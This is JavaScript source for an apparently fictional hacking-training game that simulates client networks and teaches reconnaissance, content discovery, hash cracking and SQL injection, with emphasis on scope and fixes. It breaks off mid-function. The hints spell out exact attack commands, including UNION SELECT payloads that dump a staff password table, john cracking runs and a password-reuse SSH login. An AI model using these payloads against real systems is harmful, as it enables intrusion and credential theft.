// Every machine, contract and lesson in the game.
// All of it is fictional: addresses are private ranges, and nothing here touches a real network.

// File shorthand: F(content, owner, mode). Directories are implied; D() sets one with its own permissions.
const F = (c, o = 'root', m = '644', x = {}) => ({ c, o, m, ...x });
const D = (o = 'root', m = '755') => ({ d: 1, o, m });
const passwdFile = users => F(['root:x:0:0:root:/root:/bin/bash', 'daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin', 'www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin', ...users.map((u, i) => `${u}:x:${1000 + i}:${1000 + i}::/home/${u}:/bin/bash`)].join('\n') + '\n');
const SUID = ['/usr/bin/sudo', '/usr/bin/passwd', '/usr/bin/su', '/usr/bin/mount'];
function linux(name, ip, o) {
  const users = Object.keys(o.users || {}).filter(u => u !== 'root');
  const files = { '/etc/hostname': F(name + '\n'), '/etc/passwd': passwdFile(users), '/etc/shadow': F('root:!locked:20400:0:99999:7:::\n', 'root', '640'), '/etc/hosts': F(`127.0.0.1 localhost\n${ip} ${name}\n`), '/etc/os-release': F('PRETTY_NAME="Ubuntu 24.04 LTS"\nID=ubuntu\n'), '/root': D('root', '700'), '/tmp': D('root', '777'), '/bin/bash': F('\x7fELF bash', 'root', '755'), '/etc/crontab': F('# m h dom mon dow user command\n17 *  * * *  root  run-parts /etc/cron.hourly\n') };
  for (const s of SUID) files[s] = F('\x7fELF', 'root', '4755');
  for (const u of users) files['/home/' + u] = D(u, '750');
  return { name, ip, nets: ['vpn'], ports: [], os: 'Linux', ...o, files: { ...files, ...(o.files || {}) } };
}
const page = (title, body) => `<!doctype html>\n<html>\n<head><title>${title}</title></head>\n<body>\n${body}\n</body>\n</html>\n`;
const html = (body, headers = {}) => ({ status: 200, headers: { 'Content-Type': 'text/html', ...headers }, body });
const nope = () => ({ status: 404, headers: { 'Content-Type': 'text/html' }, body: page('404 Not Found', '<h1>404 Not Found</h1>') });
// Static site: a map of path to text or function. A path ending in / also answers a 301 without the slash, like nginx does.
const site = (map, server = 'nginx/1.24.0') => req => {
  let r = map[req.path];
  if (r === undefined && map[req.path + '/'] !== undefined) return { status: 301, headers: { Server: server, Location: req.path + '/' }, body: page('301 Moved Permanently', '<h1>301 Moved Permanently</h1>') };
  if (r === undefined) r = nope();
  if (typeof r === 'function') r = r(req);
  if (typeof r === 'string') r = html(r);
  return { ...r, headers: { Server: server, ...r.headers } };
};
const listing = (path, items) => page('Index of ' + path, `<h1>Index of ${path}</h1><hr><pre>\n<a href="../">../</a>\n${items.map(([n, s]) => `<a href="${n}">${n}</a>   12-Nov-2026 03:00   ${s}`).join('\n')}\n</pre><hr>`);

const WORDS_WEB = '.git/HEAD about account admin api app archive assets auth backup bin blog cart cgi-bin config contact css data db dev docs download downloads export files forum help images img inc index.html index.php js lib login logs mail media menu news old orders phpinfo.php portal private products public readme.txt robots.txt search server-status shop sitemap.xml staging static status stats store support temp test tmp tools upload uploads user users wiki wp-admin'.split(' ');
const WORDS_PW = '123456 password 123456789 12345678 qwerty abc123 111111 iloveyou admin welcome monkey login princess dragon sunshine master football shadow baseball letmein trustno1 superman michael batman starwars hello freedom whatever passw0rd ninja mustang jordan harley ranger buster thomas tigger robert soccer hockey killer george charlie andrew michelle pepper daniel access joshua maggie ginger summer winter spring autumn london chelsea arsenal liverpool rainbow butterfly purple orange banana cookie chocolate coffee cheese biscuit pumpkin vinyl nirvana metallica bluebird finch sparrow falcon ledger account finance payroll money dollar secret computer internet server network changeme default guest letmein1 bluesky seaside harbour lantern copper silver golden diamond crystal phoenix eagle tiger panther dolphin turtle rabbit forklift trucker pallet cargo container shipping'.split(' ');

// ---------- the player's own machine ----------
function gateway(user) {
  const h = '/home/' + user, r = rng(41), names = ['ines', 'tomas', 'wren', 'bayo', 'mags', 'cleaner', 'courier'];
  let log = '';
  for (let i = 0; i < 180; i++) {
    const mm = lpad(i * 7 % 60, 2).replace(' ', '0'), hh = String(7 + Math.floor(i / 16)).padStart(2, '0');
    log += i === 117 ? `${hh}:${mm} door-2 NOTE badge printer test, code LANTERN-7734, please ignore\n` : `${hh}:${mm} door-${1 + Math.floor(r() * 4)} ${r() < .13 ? 'denied ' : 'granted'} ${names[Math.floor(r() * names.length)]}\n`;
  }
  return linux('kestrel', '10.8.0.2', {
    nets: ['vpn', 'local'], laptop: 1, users: { [user]: { pw: 'kestrel' } }, sudoAll: user, player: true,
    files: {
      [h + '/welcome.txt']: F(`Welcome to Lantern Row Security.

This is an ordinary laptop with an ordinary Linux on it. No magic
hacker machine: the job is done with a terminal, a browser, and
patience. Install the tools you want with "sudo apt install".

  1. We break into things because the owner asked us to, in writing.
     Every job says what you may touch. Everything else is off
     limits, even when the door is open.
  2. Being noisy has a cost. The client's defenders are watching.
  3. The report is the product. Getting in is only half the job.

Nobody will tell you which button to press. Poke around. If you are
stuck, ask me in Messages.

Some files hide. On Linux, a name that starts with a dot does not
show in a normal listing. There is one in this folder.

- Mags
`, user),
      [h + '/.clearance']: F('Clearance: PROVISIONAL\nIssued by: Mags Okafor, Lantern Row Security\nNext: look in ~/training for the office door log.\n', user),
      [h + '/training/door.log']: F(log, user),
      [h + '/training/README']: F('180 lines from our own office doors. Nobody reads 180 lines.\nUse grep to pull out the ones that matter.\n', user),
      [h + '/work']: D(user, '755'),
      '/usr/share/wordlists/web-common.txt': F(WORDS_WEB.join('\n') + '\n'),
      '/usr/share/wordlists/passwords.txt': F(WORDS_PW.join('\n') + '\n')
    }
  });
}
const doorLog = u => gateway(u).files['/home/' + u + '/training/door.log'].c;

// ---------- SQL database behind the record shop (contract 4) ----------
const SHOP = {
  products: { cols: ['id', 'name', 'price', 'stock'], rows: [[1, 'Night Bus to Leith (LP)', '24.00', 6], [2, 'Salt Radio (LP)', '19.50', 2], [3, 'Tape Hiss Lullabies (EP)', '12.00', 11], [4, 'Unreleased: Pier Sessions', '0.00', 0]] },
  staff: { cols: ['id', 'username', 'password'], rows: [[1, 'rosa', md5('turntable-Kiln-40')], [2, 'admin', md5('vinyl2026')], [3, 'dev', md5('Xq7!mm20-pour')]] }
};
// Stands in for: "SELECT name, price, stock FROM products WHERE id = " + id
function shopQuery(raw, DB = SHOP, dbn = 'tidewheel') {
  const err = e => ({ err: e }), t0 = Object.keys(DB)[0], N = DB[t0].cols.length - 1;
  let s = raw.replace(/\/\*.*?\*\//g, ' ').replace(/(--\s.*|--$|#.*)$/, '').trim();
  if ((s.match(/'/g) || []).length % 2) return err(`You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '${raw.slice(raw.indexOf("'"))}' at line 1`);
  let m, rows, order;
  const ut = s.match(/^(.*?)\bunion\s+(?:all\s+)?select\s+(.*)$/i), head = (ut ? ut[1] : s).trim();
  if (m = head.match(/^(.*?)\s*\border\s+by\s+(\w+)$/i)) { order = m[2]; if (/^\d+$/.test(order) && (+order > N || +order < 1)) return err(`Unknown column '${order}' in 'order clause'`); }
  const cond = (m && order ? m[1] : head).trim(), ps = DB[t0].rows;
  if (m = cond.match(/^(-?\d+)$/)) rows = ps.filter(r => r[0] === +m[1]);
  else if (m = cond.match(/^(-?\d+)\s+(and|or)\s+'?(\w+)'?\s*=\s*'?(\w+)'?$/i)) { const t = m[3] === m[4]; rows = ps.filter(r => /and/i.test(m[2]) ? r[0] === +m[1] && t : r[0] === +m[1] || t); }
  else return err(`You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '${cond.slice(0, 40)}' at line 1`);
  rows = rows.map(r => r.slice(1)); let kind = order ? 'order' : cond.match(/and|or/i) ? 'bool' : 'plain';
  if (ut) {
    kind = 'union';
    const t = ut[2].match(/^(.*?)(?:\s+from\s+([\w.]+)(?:\s+where\s+(.*?))?)?(?:\s+limit\s+\d+)?$/i), cols = []; let depth = 0, cur = '';
    for (const ch of t[1]) { if (ch === '(') depth++; if (ch === ')') depth--; if (ch === ',' && !depth) { cols.push(cur.trim()); cur = ''; } else cur += ch; } cols.push(cur.trim());
    if (cols.length !== N) return err('The used SELECT statements have a different number of columns');
    let src = { cols: [], rows: [[]] }; const tn = (t[2] || '').toLowerCase().replace(dbn + '.', '');
    if (tn === 'information_schema.tables') src = { cols: ['table_name', 'table_schema'], rows: Object.keys(DB).map(k => [k, dbn]) };
    else if (tn === 'information_schema.columns') src = { cols: ['column_name', 'table_name', 'table_schema'], rows: Object.entries(DB).flatMap(([k, v]) => v.cols.map(c => [c, k, dbn])) };
    else if (tn) { if (!DB[tn]) return err(`Table '${dbn}.${t[2]}' doesn't exist`); src = DB[tn]; }
    if (t[3]) for (const p of t[3].split(/\s+and\s+/i)) {
      const w = p.match(/^(\w+)\s*=\s*(?:'([^']*)'|(\d+)|(database\(\)))$/i); if (!w) return err(`You have an error in your SQL syntax near '${p}' at line 1`);
      const i = src.cols.indexOf(w[1].toLowerCase()); if (i < 0) return err(`Unknown column '${w[1]}' in 'where clause'`);
      src = { cols: src.cols, rows: src.rows.filter(r => String(r[i]) === (w[2] ?? w[3] ?? dbn)) };
    }
    let e = null; const agg = cols.some(c => /^group_concat/i.test(c));
    const val = (c, r) => {
      let q; if (/^null$/i.test(c)) return ''; if (/^-?\d+$/.test(c)) return c; if (q = c.match(/^'([^']*)'$/)) return q[1];
      if (/^(@@version|version\(\))$/i.test(c)) return '8.0.39'; if (/^database\(\)$/i.test(c)) return dbn; if (/^(user|current_user)\(\)$/i.test(c)) return 'web@localhost';
      if (q = c.match(/^concat\((.*)\)$/i)) return q[1].match(/'[^']*'|[^,]+/g).map(x => val(x.trim(), r)).join('');
      if (q = c.match(/^group_concat\((.*)\)$/i)) { const inner = q[1].match(/'[^']*'|[^,]+/g); return src.rows.map(x => inner.map(y => val(y.trim(), x)).join('')).join(','); }
      const i = src.cols.indexOf(c.toLowerCase()); if (i < 0) { e = `Unknown column '${c}' in 'field list'`; return ''; } return r[i];
    };
    const extra = (agg ? src.rows.slice(0, 1) : src.rows).map(r => cols.map(c => val(c, r))); if (e) return err(e);
    rows = rows.concat(extra); if (tn) kind = 'union:' + tn;
  }
  return { rows, kind };
}

// ---------- contracts ----------
// on(event, data): return true when the objective is met. answer: what `submit` accepts.
// hints go from a nudge, to the tool, to the exact command (the last one costs part of the fee).
const HQ = [55.95, -3.19];
const CONTRACTS = [
{ id: 'c0', title: 'Orientation', client: 'Lantern Row Security', place: 'Edinburgh', at: HQ, relay: null, pay: 200, xp: 50, skill: 'Linux command line',
  brief: `First day. Before you touch a client's network, show me you can move around your own machine. Everything in this trade happens at a prompt: reading files, finding the odd line in a big log, joining small tools together.\n\nOpen a terminal and have a look around your home folder. There is a welcome note, a file that does not want to be seen, and 180 lines of log from our office doors.`,
  scope: { in: ['10.8.0.2  kestrel, your own machine'], out: [], note: 'You own it. Break what you like.' },
  hosts: () => [],
  obj: [
    { t: 'Read welcome.txt', why: 'cat prints a file. You will read hundreds of config files this way.', on: (e, d) => e === 'read' && /welcome\.txt$/.test(d.path), h: ['A folder listing comes first, then the file.', 'ls lists files. cat prints one.', 'cat welcome.txt'] },
    { t: 'Find and read the hidden file', why: 'Dotfiles hold settings, shell history and sometimes keys. Always list with -a.', on: (e, d) => e === 'read' && /\.clearance$/.test(d.path), h: ['Names that start with a dot are left out of a normal listing.', 'ls has a flag that shows all files: -a', 'ls -a then cat .clearance'] },
    { t: 'The badge code hidden in training/door.log', why: 'grep pulls the lines you want out of a file of any size. It is the tool you will use most.', answer: () => 'LANTERN-7734', h: ['The code sits on a line that says NOTE.', 'grep WORD FILE prints only the lines that contain WORD.', 'grep NOTE training/door.log then submit LANTERN-7734'] },
    { t: 'How many entries in door.log were denied?', why: 'Counting events is how you tell a typo from an attack. Joining tools with | is the heart of the Unix shell.', answer: g => String(doorLog(g.user).split('\n').filter(l => /denied/.test(l)).length), h: ['You could count by hand. Do not count by hand.', 'grep has -c to count matching lines, or pipe grep into wc -l.', 'grep -c denied training/door.log then submit the number'] }
  ],
  quiz: [
    { q: 'What makes a penetration test legal?', a: ['Written permission from the owner, with a defined scope', 'Using only free and open source tools', 'Telling the owner after you find something', 'Not taking any files'], w: 'Authorization has to come first. Without it, the same commands are a crime in most countries, even if you meant well.' },
    { q: 'What does the | character do in a shell?', a: ['Feeds the output of one command into the next', 'Runs both commands as root', 'Saves the output to a file', 'Repeats the last command'], w: '> saves to a file. | connects programs, so "grep denied door.log | wc -l" counts matches.' }
  ],
  fix: 'Nothing to fix here. You are cleared for client work.' },

{ id: 'c1', title: 'The open reading room', client: 'Brightwater Public Library', place: 'Halifax', at: [44.65, -63.57], relay: [51.5, -.12], pay: 600, xp: 100, skill: 'Reconnaissance and port scanning',
  brief: `Brightwater runs one small server for its catalogue. The volunteer who set it up has moved away and nobody knows what is switched on.\n\nFind out what is listening, and whether any of it lets in people it should not. Read the scope first: the clinic next door shares their network.`,
  scope: { in: ['10.20.1.5  catalogue.brightwater.example'], out: ['10.20.1.9  a dental clinic on the same network, not our client'], note: 'Testing window: any time. No denial of service.' },
  hosts: () => [
    linux('catalogue', '10.20.1.5', { dns: 'catalogue.brightwater.example', users: { helen: { pw: 'nR8-vault-otter' } },
      ports: [[21, 'ftp', 'vsftpd 3.0.5', 'ftp-anon: Anonymous FTP login allowed (FTP code 230)'], [22, 'ssh', 'OpenSSH 9.6p1 Ubuntu'], [80, 'http', 'nginx 1.24.0', 'http-title: Brightwater Catalogue']],
      ftp: { 'README.txt': 'Nightly export folder. Helen: please turn anonymous access off once the new catalogue is live! (2023)\n', 'opening_hours.txt': 'Mon-Fri 9-6, Sat 10-4\n', 'patrons_export.csv': 'card,name,email,phone,late_fees\n20114,M. Abara,m.abara@mail.example,555-0142,0.00\n20115,J. Lindqvist,jl@mail.example,555-0190,4.50\n20116,P. Osei,posei@mail.example,555-0113,0.00\n20117,R. Vance,rvance@mail.example,555-0177,12.00\n... 4,212 more rows\n' },
      web: site({ '/': page('Brightwater Catalogue', '<h1>Brightwater Catalogue</h1>\n<p>Search 61,000 titles.</p>') }) }),
    linux('clinic', '10.20.1.9', { oos: 'Harbour Dental', ports: [[445, 'smb', 'Samba']] })
  ],
  obj: [
    { t: 'Know the rules of engagement', why: 'You now know what you may touch. The clinic is one digit away and scanning it would be an offence.', on: e => e === 'scope', h: ['Mags told you the command in the welcome file.', 'Type scope.', 'scope'] },
    { t: 'Scan the server and identify the service versions', why: 'Each open port is a program waiting for strangers. The version tells you which known problems to look up.', on: (e, d) => e === 'scan' && d.ip === '10.20.1.5' && d.sv, h: ['You need a port scanner.', 'nmap finds open ports. Add -sV to ask each service what it is.', 'nmap -sV 10.20.1.5'] },
    { t: 'Log in to the FTP service without an account', why: 'Anonymous FTP was built for public downloads. Left on by accident, it is an unlocked door.', on: (e, d) => e === 'login' && d.svc === 'ftp', h: ['Old FTP servers often accept a guest name.', 'Connect with ftp ADDRESS and use the name anonymous.', 'ftp 10.20.1.5 then name anonymous, and just press Enter for the password'] },
    { t: 'Download the file that should not be public, and read it', why: 'Over 4,000 people have their name, email and phone exposed. This is the proof your report needs. In real life you would take one row, not the lot.', on: (e, d) => e === 'read' && /patrons_export/.test(d.path) && d.host === '10.8.0.2', h: ['List the files on the FTP server.', 'Inside ftp: ls, then get FILENAME, then bye. Read it on your own machine.', 'get patrons_export.csv then bye then cat patrons_export.csv'] }
  ],
  quiz: [
    { q: 'What is the finding?', a: ['Anonymous FTP exposes patron records', 'nginx 1.24.0 is running on port 80', 'SSH is reachable from the network', 'The server uses Ubuntu'], w: 'An open port is a fact, not a finding. A finding is something that causes harm.' },
    { q: 'How severe is it?', a: ['High: personal data, no login needed', 'Low: FTP is an old protocol', 'Informational: the file is only a CSV', 'None: nobody has complained'], w: 'Severity weighs how easy it is against how much it hurts. This takes no skill and leaks personal data.' },
    { q: 'What should they do first?', a: ['Disable anonymous FTP and remove the export', 'Rename the file so it is harder to guess', 'Move FTP to a different port', 'Put a warning in the README'], w: 'Hiding a door is not locking it. In vsftpd the setting is anonymous_enable=NO.' }
  ],
  fix: 'Set anonymous_enable=NO, retire FTP for SFTP, delete the export, and check the logs for who else downloaded it.' },

{ id: 'c2', title: 'Crumbs', client: 'Juniper & Rye Bakeries', place: 'Lyon', at: [45.76, 4.84], relay: [52.37, 4.9], pay: 900, xp: 140, skill: 'Web content discovery',
  brief: `Forty bakeries, one website. Their developer swears nothing sensitive is on it, because "there are no links to anything sensitive".\n\nPages without links still answer if you ask for them by name. Ask for a lot of names.`,
  scope: { in: ['10.31.4.20  www.juniper-rye.example'], out: [], note: 'You may try any credentials you find against this server.' },
  hosts: () => [linux('oven', '10.31.4.20', { dns: 'www.juniper-rye.example', users: { deploy: { pw: 'Rye-Starter-88' } },
    ports: [[22, 'ssh', 'OpenSSH 9.6p1 Ubuntu'], [80, 'http', 'nginx 1.24.0', 'http-robots.txt: 1 disallowed entry /staging/']],
    web: site({
      '/': page('Juniper & Rye', '<h1>Bread, every morning.</h1>\n<a href="/menu">Menu</a> <a href="/contact">Contact</a>\n<!-- TODO(marc): nightly job still drops a copy of the site in the web root. move it! -->'),
      '/menu': page('Menu', '<ul><li>Rye sourdough</li><li>Juniper bun</li></ul>'), '/contact': page('Contact', '<p>bonjour@juniper-rye.example</p>'),
      '/robots.txt': () => ({ status: 200, headers: { 'Content-Type': 'text/plain' }, body: 'User-agent: *\nDisallow: /staging/\n' }),
      '/staging/': () => ({ status: 403, headers: {}, body: page('403 Forbidden', '<h1>403 Forbidden</h1>') }),
      '/backup/': listing('/backup/', [['site-config.php.bak', '412'], ['menu-2024.pdf', '88K']]),
      '/backup/menu-2024.pdf': '%PDF-1.4 (a very nice menu)\n',
      '/backup/site-config.php.bak': () => ({ status: 200, headers: { 'Content-Type': 'application/octet-stream' }, body: "<?php\n// Juniper & Rye site config\n$db_host = 'localhost';\n$db_name = 'bakery';\n$db_user = 'deploy';\n$db_pass = 'Rye-Starter-88';\n$debug   = false;\n" })
    }),
    files: { '/home/deploy/orders-today.txt': F('Lyon Croix-Rousse: 140 loaves\nLyon Bellecour: 210 loaves\nGrenoble: 95 loaves\n', 'deploy'), '/home/deploy/.bash_history': F('cd /var/www\nmysql -u deploy -p bakery\nsudo -l\nexit\n', 'deploy', '600') } })],
  obj: [
    { t: 'Fetch robots.txt and see what they would rather hide', why: 'robots.txt asks search engines to stay away. It is a polite note, not a lock, and it hands you a list of places to look.', on: (e, d) => e === 'http' && d.path === '/robots.txt', h: ['Sites publish a file that tells search engines where not to go.', 'curl fetches a URL and prints it.', 'curl http://10.31.4.20/robots.txt'] },
    { t: 'Discover unlinked folders with a wordlist', why: 'gobuster asks for every name on a list and reports which ones exist. 403 means "it is here, but no". 301 means "it is a folder".', on: (e, d) => e === 'bust' && d.ip === '10.31.4.20', h: ['Guessing by hand is slow. Use a tool and a wordlist.', 'gobuster dir needs -u for the URL and -w for the wordlist, which lives in /usr/share/wordlists.', 'gobuster dir -u http://10.31.4.20 -w /usr/share/wordlists/web-common.txt'] },
    { t: 'Read the leaked configuration file', why: 'The server runs .php files but hands out .bak files as plain text. One stray copy gave away the database password.', on: (e, d) => e === 'http' && /site-config/.test(d.path), h: ['One of the folders you found lists its contents.', 'Look inside /backup/ with the slash at the end, then fetch the .bak file.', 'curl http://10.31.4.20/backup/site-config.php.bak'] },
    { t: 'Check whether that password was reused for SSH', why: 'It was. Password reuse turns one small leak into a login. Attackers always try a found password everywhere.', on: (e, d) => e === 'login' && d.user === 'deploy', h: ['People reuse passwords. What else is running on this server?', 'ssh USER@ADDRESS opens a remote shell. Use the username and password from the file.', 'ssh deploy@10.31.4.20 with password Rye-Starter-88'] }
  ],
  quiz: [
    { q: 'Which two weaknesses combined to let you in?', a: ['A backup in the web root, and a reused password', 'An old nginx, and an open port 22', 'robots.txt, and an HTML comment', 'A weak password, and no firewall'], w: 'The password was strong. It did not matter, because it was published and then used twice.' },
    { q: 'Why is robots.txt not a security control?', a: ['It is only a request, and anyone can read it', 'It only works over HTTPS', 'It has to be signed first', 'It blocks people but not scanners'], w: 'Well-behaved crawlers obey it. Nobody else has to.' },
    { q: 'What is the most complete fix?', a: ['Remove the backup, change the password, use SSH keys, stop the job', 'Turn off directory listing', 'Add /backup/ to robots.txt', 'Rename backup to something random'], w: 'Once a password has leaked, deleting the file is not enough. Assume someone has it and change it.' }
  ],
  fix: 'Delete the backup, change the leaked password everywhere it was used, write backups outside the web root, and move SSH to keys only.' },

{ id: 'c3', title: 'Hash it out', client: 'Marrow & Finch Accountants', place: 'Singapore', at: [1.35, 103.82], relay: [25.2, 55.27], pay: 1100, xp: 160, skill: 'Password hashing and cracking',
  brief: `No break-in this time. Marrow & Finch sent us their password table and asked how bad it is. It is in your work folder.\n\nA hash runs one way: you cannot turn it back into the password. But you can hash a guess and compare. Fast hashes allow a great many guesses.`,
  scope: { in: ['~/work/finch/hashes.txt  supplied by the client'], out: [], note: 'Offline audit. Do not log in with anything you recover.' },
  hosts: () => [],
  setup: g => {
    const h = '/home/' + g.user + '/work/finch/';
    g.home.files[h + 'hashes.txt'] = F([['okoro', md5('finch')], ['belle', md5('sunshine')], ['tan', md5('ledger2025')], ['marrow', md5('Finch2026!')], ['priya', md5('sunshine')], ['ivers', '$2b$12$Yq3kWm0ZrJt8vLxP5sNfUeH1oGc7DbA9iTqXuR2nEwMz4KjFh6SvC']].map(x => x.join(':')).join('\n') + '\n', g.user);
    g.home.files[h + 'note.txt'] = F('From: IT, Marrow & Finch\n\nPassword policy: at least 8 characters, one capital, one number, one symbol.\nWe moved ONE account to the new login system as a trial. The rest are on the old one.\n', g.user);
  },
  obj: [
    { t: 'Identify what kind of hash okoro has', why: 'MD5 is 32 hex characters. It was designed to be fast, which is exactly wrong for passwords.', on: (e, d) => e === 'hashid' && d.type === 'md5', h: ['Look at the file, then ask a tool what the long string is.', 'hashid takes one hash. Copy the part after the colon.', () => 'hashid ' + md5('finch')] },
    { t: 'Crack at least three accounts with a wordlist', why: 'A laptop with a graphics card tries billions of MD5 guesses a second. Any password on a public list falls at once.', on: (e, d, g) => (e === 'crack' && g.cracked.size >= 3), h: ['Hash every word on a list and compare.', 'john takes --wordlist=FILE and the hash file. The password list is in /usr/share/wordlists.', 'john --wordlist=/usr/share/wordlists/passwords.txt ~/work/finch/hashes.txt'] },
    { t: 'Crack marrow, whose password follows the company policy', why: 'Finch2026! passes every policy rule and falls in a second, because people satisfy rules in the same few ways: a capital first, a year, then a symbol.', on: (e, d) => e === 'crack' && d.pw === 'Finch2026!', h: ['The word list has plain words. People add a capital, a year and a symbol.', 'john can bend each word into common variations with --rules.', 'john --wordlist=/usr/share/wordlists/passwords.txt --rules ~/work/finch/hashes.txt'] },
    { t: 'Which username did not fall?', why: 'ivers is on bcrypt, which is slow on purpose and salted. At a few guesses a second even a modest password can hold.', answer: () => 'ivers', h: ['Compare the cracked list with the file.', 'john --show FILE lists what you have. One hash starts with $2b$.', 'submit ivers'] }
  ],
  quiz: [
    { q: 'belle and priya have identical hashes. Why is that bad?', a: ['No salt: the same password always gives the same hash', 'They share a computer', 'MD5 has run out of values', 'One of them copied the other'], w: 'A salt is random data mixed in per user. It makes equal passwords look different and defeats precomputed tables.' },
    { q: 'What should store the passwords instead?', a: ['A slow salted hash such as Argon2id or bcrypt', 'SHA-256, because it is longer', 'AES encryption with a secret key', 'MD5 applied twice'], w: 'Longer is not slower. SHA-256 is also built for speed. Password hashes should cost real time and memory.' },
    { q: 'What is the best advice on policy?', a: ['Favour length, block known-bad passwords, add a second factor', 'Force a change every 30 days', 'Require two symbols instead of one', 'Ban password managers'], w: 'This is the direction NIST SP 800-63B takes: length and screening over composition rules and forced changes.' }
  ],
  fix: 'Finish the move to bcrypt or Argon2id, reset every MD5 account, screen new passwords against breach lists, and add a second factor.' },

{ id: 'c4', title: 'Side B', client: 'Tidewheel Records', place: 'Sao Paulo', at: [-23.55, -46.63], relay: [38.72, -9.14], pay: 1500, xp: 220, skill: 'SQL injection',
  brief: `An online record shop. Each record has a page at /product?id=1. Their developer glues that id straight into a database query.\n\nThe query looks like this:\n\n  SELECT name, price, stock FROM products WHERE id = [whatever you typed]\n\nFind out how far "whatever you typed" can go.`,
  scope: { in: ['10.44.0.12  shop.tidewheel.example'], out: [], note: 'Read only. Do not change or delete data.' },
  hosts: () => [linux('tidewheel', '10.44.0.12', { dns: 'shop.tidewheel.example', users: { app: { pw: 'zz-not-for-you-91' } }, ports: [[80, 'http', 'nginx 1.24.0', 'http-title: Tidewheel Records']],
    web: site({
      '/': page('Tidewheel Records', '<h1>Tidewheel Records</h1>\n<a href="/product?id=1">Night Bus to Leith</a>\n<a href="/product?id=2">Salt Radio</a>\n<a href="/product?id=3">Tape Hiss Lullabies</a>\n<a href="/admin">Staff</a>'),
      '/product': req => {
        const q = shopQuery(req.query.id ?? ''); req.emit('sql', { ...q, raw: req.query.id });
        if (q.err) return { status: 500, headers: { 'Content-Type': 'text/html' }, body: page('Error', `<p class="error">Database error: ${q.err}</p>`) };
        return page('Product', q.rows.length ? q.rows.map(r => `<div class="product"><h2>${r[0]}</h2><span>Price: ${r[1]}</span> <span>In stock: ${r[2]}</span></div>`).join('\n') : '<p>No such record.</p>');
      },
      '/admin': req => {
        if (req.method === 'POST') { const f = req.form; if (f.username === 'admin' && f.password === 'vinyl2026') { req.emit('login', { svc: 'web', user: 'admin' }); return page('Staff', '<h1>Welcome, admin</h1>\n<p>Orders today: 31. Refund button: enabled.</p>'); } return { status: 401, headers: {}, body: page('Staff', '<p>Wrong username or password.</p>') }; }
        return page('Staff', '<form method="post" action="/admin">\n  <input name="username">\n  <input name="password" type="password">\n  <button>Sign in</button>\n</form>');
      }
    }) })],
  obj: [
    { t: 'Break the query: make the page show a database error', why: 'One stray quote reached the database as code, not as data. That is the whole vulnerability.', on: (e, d) => e === 'sql' && d.err && /'/.test(d.raw), h: ['What character ends a piece of text in SQL?', 'Request a product page and add a single quote after the id. Wrap the URL in double quotes so the shell leaves it alone.', `curl "http://10.44.0.12/product?id=1'"`] },
    { t: 'Work out how many columns the query returns, using ORDER BY', why: 'ORDER BY 3 works and ORDER BY 4 fails, so there are three columns. You need that number to add rows of your own.', on: (e, d) => e === 'sql' && /order.by.4/i.test(d.raw || '') && d.err, h: ['Sorting by a column that does not exist gives an error.', 'Try ORDER BY 1, 2, 3 and so on until it fails. In a URL, write + for each space.', 'curl "http://10.44.0.12/product?id=1+ORDER+BY+4"'] },
    { t: 'List the database tables with UNION SELECT', why: 'UNION glues a second result onto the first. information_schema is where MySQL describes itself.', on: (e, d) => e === 'sql' && /information_schema.tables/.test(d.kind || ''), h: ['UNION SELECT adds rows from anywhere, as long as the column count matches.', 'Select table_name from information_schema.tables, and fill the other two columns with 2 and 3.', 'curl "http://10.44.0.12/product?id=0+UNION+SELECT+table_name,2,3+FROM+information_schema.tables"'] },
    { t: 'Read the usernames and password hashes from the staff table', why: 'A public product page just handed out staff credentials. Nothing was "broken into": the site answered the question it was asked.', on: (e, d) => e === 'sql' && d.kind === 'union:staff' && /password/i.test(d.raw), h: ['You know the table. Which columns does it have?', 'information_schema.columns lists them: id, username, password. Now select two of them from staff.', 'curl "http://10.44.0.12/product?id=0+UNION+SELECT+username,password,3+FROM+staff"'] },
    { t: 'Crack the admin hash and sign in at /admin', why: 'You chained three weaknesses: injection, a fast hash and a guessable password. Any one fix would have broken the chain.', on: (e, d) => e === 'login' && d.svc === 'web', h: ['You did this last job. Put the hash in a file for john.', 'echo "admin:HASH" > ~/work/shop.txt then john with --rules. Then send the form with curl -d "username=...&password=..."', 'john --wordlist=/usr/share/wordlists/passwords.txt --rules ~/work/shop.txt then curl -d "username=admin&password=vinyl2026" http://10.44.0.12/admin'] }
  ],
  quiz: [
    { q: 'What is the root cause?', a: ['User input is joined into the query as code', 'MySQL 8.0 is out of date', 'The error message is too detailed', 'The id is visible in the URL'], w: 'Detailed errors made it easier, but hiding them only slows an attacker down. The bug is mixing code and data.' },
    { q: 'What is the right fix?', a: ['Parameterized queries (prepared statements)', 'Block the word UNION', 'Remove quotes from the input', 'Use POST instead of GET'], w: 'With a parameter, the database is told the query first and the value second. The value can never become code. Block lists get bypassed.' },
    { q: 'What would limit the damage next time?', a: ['A database account that can read only what the page needs', 'A longer product id', 'A faster server', 'A second copy of the database'], w: 'The shop account could read the staff table for no reason. Least privilege makes any one bug smaller.' }
  ],
  fix: 'Use prepared statements everywhere, give the shop its own limited database user, show generic errors, and rehash staff passwords.' },

{ id: 'c5', title: 'Invoice 1042', client: 'Postbox Courier', place: 'Nairobi', at: [-1.29, 36.82], relay: [41.01, 28.98], pay: 1800, xp: 240, skill: 'Broken access control',
  brief: `Postbox gave us an ordinary customer account and one question: can a customer see anything that is not theirs?\n\nLogin: tester\nPassword: parcel-test\n\nSign in with POST /login. The site gives you a session cookie, and curl can send it back with -b. Your own invoice is /api/invoices/1042.`,
  scope: { in: ['10.52.8.30  portal.postbox.example'], out: [], note: 'One extra record is enough proof. Do not download them all.' },
  hosts: () => { const inv = { 1040: 'Halden Optics', 1041: 'S. Marchetti', 1042: 'tester', 1043: 'Kivu Coffee' }; const files = {
      '/var/www/files/terms.txt': F('Postbox terms of carriage. Do not post soup.\n'), '/var/www/files/rates.txt': F('Small 4.00  Medium 6.50  Large 11.00\n'),
      '/var/www/.env': F('APP_ENV=production\nSESSION_SECRET=hunter-green-umbrella\n', 'www-data') };
    const h = linux('postbox', '10.52.8.30', { dns: 'portal.postbox.example', users: { ops: { pw: 'qk-44-lorry' }, wanjiru: { pw: 'long-rains-in-april' } }, ports: [[80, 'http', 'nginx 1.24.0', 'http-title: Postbox Portal']], files });
    const auth = f => req => req.cookies.session === 'tst-7f3a91c2' ? f(req) : { status: 401, headers: { 'Content-Type': 'application/json' }, body: '{"error":"not signed in"}\n' };
